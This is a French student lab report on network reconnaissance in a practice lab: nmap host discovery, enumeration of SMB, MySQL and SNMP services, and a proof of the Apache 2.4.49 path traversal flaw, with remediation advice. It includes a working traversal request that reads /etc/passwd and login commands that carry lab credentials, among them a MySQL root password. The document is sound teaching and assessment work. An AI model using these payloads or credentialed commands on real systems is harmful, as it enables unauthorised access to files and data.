# TP2 — Fiche de renseignement : Nmap & Reconnaissance

**Auteurs :** Munguia Coca, Gaspard

> Fiche de reconnaissance réseau réalisée dans le cadre du TP2 (laboratoire ACME / ENUM) : découverte des machines, énumération des services et analyse des risques associés.


## Mission 1 — Découverte réseau

### Réseau `172.21.0.0/24`

Commande de découverte : `sudo nmap -sn 172.21.0.0/24`

| # | Hôte | Information | Méthode |
|---|------|-------------|---------|
| 1 | `172.21.0.10` | Port **80/tcp** ouvert — HTTP : Apache httpd 2.4.69 | `sudo nmap -sn 172.21.0.0/24` |
| 2 | `172.21.0.11` | Port **22/tcp** ouvert — SSH : OpenSSH 8.9p1 (Ubuntu) | `sudo nmap -sn 172.21.0.0/24` |
| 3 | `172.21.0.13` | Port **6379/tcp** ouvert — Redis | `sudo nmap -sn 172.21.0.0/24` |
| 4 | `172.21.0.14` | Aucun port ouvert | `sudo nmap -sn 172.21.0.0/24` |
| 5 | `172.21.0.1` | Interface de la VM (Kali) | `sudo nmap -sn 172.21.0.0/24` |

###  Réseau `172.22.0.0/24`

Commande de découverte : `sudo nmap -sn 172.22.0.0/24`

| # | Hôte | Information | Méthode |
|---|------|-------------|---------|
| 1 | `172.22.0.12` | Port **3306/tcp** ouvert — MySQL 8.0.43 | `sudo nmap -sn 172.22.0.0/24` |
| 2 | `172.22.0.13` | Ports **139/tcp** et **445/tcp** ouverts — NetBIOS-SSN / Samba 4 | `sudo nmap -sn 172.22.0.0/24` |
| 3 | `172.22.0.14` | Port **161/udp** ouvert — SNMP | `sudo nmap -sn 172.22.0.0/24` |
| 4 | `172.22.0.1` | Interface de la VM (Kali) | `sudo nmap -sn 172.22.0.0/24` |

### Scans approfondis et scripts NSE

```bash
nmap -sC 172.21.0.10,11
nmap -p6379 --script redis-info 172.21.0.13
```

Ces scripts fournissent plusieurs informations supplémentaires :

| Machine | Service | Informations obtenues |
|---------|---------|-----------------------|
| `172.21.0.10` | HTTP | Nom du serveur web : `webserver` ; présence d'une méthode HTTP jugée risquée : **`TRACE`** |
| `172.21.0.11` | SSH | Algorithmes de clés d'hôte utilisés : **ECDSA** et **ED25519** |
| `172.21.0.13` | Redis | Informations sur le service : distribution utilisée, nombre de clients connectés |

Les informations Redis permettent notamment de confirmer que l'adresse `172.21.0.1` (ou `172.22.0.1`) correspond à l'interface réseau de ma machine virtuelle Kali.

###  Comparaison des types de scan : `-sS` vs `-sT`

```bash
sudo nmap -sS -p22,80 172.21.0.11
nmap -sT -p22,80 172.21.0.11
```

| Critère | `-sS` (TCP SYN) | `-sT` (TCP Connect) |
|---------|-----------------|---------------------|
| Fonctionnement | Envoie un paquet SYN et analyse la réponse **sans établir de connexion complète**. Si le port est ouvert (SYN/ACK), Nmap répond généralement par un RST. | Utilise l'appel système `connect()` pour **établir une connexion TCP complète**. |
| Privilèges | Généralement **root** requis | Pas besoin de root |
| Vitesse | Généralement plus rapide | Généralement plus lent |
| Discrétion | Détectable par les systèmes de surveillance | Détectable par les systèmes de surveillance |

> Dans les deux cas, le scan reste **détectable** par les outils de supervision réseau.

---

## Mission 2 — Énumération des services

### 1.1 — Partage de fichiers SMB (`172.22.0.13`)

**Objectif :** vérifier si des documents sont accessibles sur le serveur de partage, et lesquels.

```bash
smbclient -L //172.22.0.13 -U '%' -N
```

Cette commande liste les partages disponibles sans authentification. Chaque partage est ensuite testé un à un, sans mot de passe :

| Partage | Résultat | Interprétation |
|---------|----------|----------------|
| `/public` | Accès autorisé | Lecture des fichiers et dossiers possible, exécution de commandes possible |
| `/staff` | `ACCESS DENIED` | Un mot de passe est requis |

L'accès à `/staff` est confirmé avec le compte fourni par ACME :

```bash
smbclient //172.22.0.13/staff -U 'jdoe%Summer2024!' -c 'ls; get staff_roster.txt -'
```

*Voir capture d'écran en preuve.*

**Problème identifié :** des informations privées sont accessibles publiquement, ce qui peut compromettre l'infrastructure de l'entreprise.

**Solution proposée :**
- Analyser les documents partagés sans mot de passe et identifier ceux qui contiennent des données sensibles.
- Retirer ces données du partage public.
- Réserver les documents internes aux utilisateurs autorisés.

---

### 1.2 — Base de données MySQL (`172.22.0.12`)

La machine hébergeant la base de données est joignable avec un compte administrateur :

```bash
mysql -h 172.22.0.12 -u root -p'enumR0ot' --skip-ssl
```

Une fois connecté, la base peut être parcourue librement :

- Le système contient **5 bases de données**, dont une base **`employees`**.
- Cette base contient des **données sensibles** exploitables par un fraudeur, par exemple pour envoyer des e-mails de phishing.
- Des **mots de passe sont stockés en clair** (voir captures d'écran).
- Des **liens vers des portails de connexion** y figurent, pouvant eux-mêmes donner accès à des données sensibles.

**Constat :** l'entreprise conserve une trace de chaque identifiant et de chaque mot de passe, ce qui peut à terme créer des failles de sécurité.

---

### 1.3 — Routeur Cisco `ENUM-2901` (SNMP)

| Information | Résultat |
|-------------|----------|
| IP | `172.22.0.14` |
| Nom | `enum-edge-router-01` |
| Version | Cisco IOS 15.7(3)M3 |
| Uptime | 79 jours |
| Contact | `noc@enum.lab` |
| Emplacement | Datacenter, Rack 12 |
| sysServices | 78 |

---

## Mission 3 — Une version, une CVE, une preuve

**Objectif :** identifier une version vulnérable d'Apache exposée dans le laboratoire, trouver la faille associée et en apporter la preuve.
 
### Étape 1 — Identification de la version
 
```bash
curl -sS -I http://127.0.0.1:8080/
```
 
Le résultat des en-têtes HTTP révèle la version du serveur : **Apache 2.4.49**.
 
### Étape 2 — Recherche de vulnérabilités connues
 
```bash
searchsploit apache 2.4.49
```
 
Cette version est associée à une faille critique connue, exploitable via un *path traversal*.
 
### Étape 3 — Preuve d'exploitation
 
```bash
curl -sS --path-as-is \
  'http://127.0.0.1:8080/icons/.%2e/.%2e/.%2e/.%2e/etc/passwd'
```
 
| Information | Détail |
|---|---|
| Version Apache | 2.4.49 |
| Type de faille | Path Traversal / accès fichier arbitraire |
| Fichier exposé | `/etc/passwd` |
| Impact | Accès à des fichiers normalement non publics du serveur |
 
**Constat :** la requête permet de lire des fichiers système en dehors de la racine web prévue, confirmant une exposition publique non voulue de fichiers sensibles.
 
**Recommandation :** l'administrateur doit mettre à jour Apache vers une version corrigée (postérieure à la 2.4.49) ne présentant pas cette faille critique, et déployer ce correctif dans les plus brefs délais.


##  Une action pour moi

